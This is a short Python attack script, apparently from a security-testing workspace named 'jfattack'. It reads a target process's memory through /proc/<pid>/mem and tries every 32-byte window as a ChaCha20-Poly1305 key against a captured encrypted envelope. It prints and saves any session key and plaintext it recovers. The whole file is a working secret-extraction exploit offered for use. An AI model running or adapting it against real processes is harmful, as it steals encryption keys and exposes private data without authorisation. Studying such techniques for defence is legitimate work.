import sys, re, json, base64
pid=int(sys.argv[1])
# Scan all readable rw-p writable mappings for both raw 32-byte keys (hard) and easier: find session_key by testing every 32-byte window against a captured envelope.
env=json.loads(open('/tmp/jfattack/mem_env.json').read())
nonce=base64.b64decode(env['nonce']); ct=base64.b64decode(env['ciphertext'])
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
maps=[l.split() for l in open(f'/proc/{pid}/maps').read().splitlines()]
mem=open(f'/proc/{pid}/mem','rb',0)
found=[]
scanned=0
for parts in maps:
    if 'r' not in parts[1] or 'w' not in parts[1]: continue
    a,b=[int(x,16) for x in parts[0].split('-')]
    # cap at 64MB per region
    if b-a>64*1024*1024: continue
    try:
        mem.seek(a); data=mem.read(b-a)
    except Exception: continue
    scanned+=len(data)
    # slide 32-byte windows on every byte (slow for 300MB; sample every 8 bytes first then fall back)
    step=1 if len(data)<40*1024*1024 else 4
    for off in range(0, len(data)-31, step):
        key=data[off:off+32]
        try:
            pt=ChaCha20Poly1305(key).decrypt(nonce, ct, None)
            found.append((hex(a+off), key.hex(), pt[:120].decode('utf-8','replace')))
            break
        except Exception:
            pass
    if found: break
print('scanned MB', scanned//1024//1024, 'found', len(found))
for f in found: print('KEY AT', f[0], f[1], 'PLAINTEXT:', f[2])
if found: open('/tmp/jfattack/mem_found_key.txt','w').write(found[0][1])
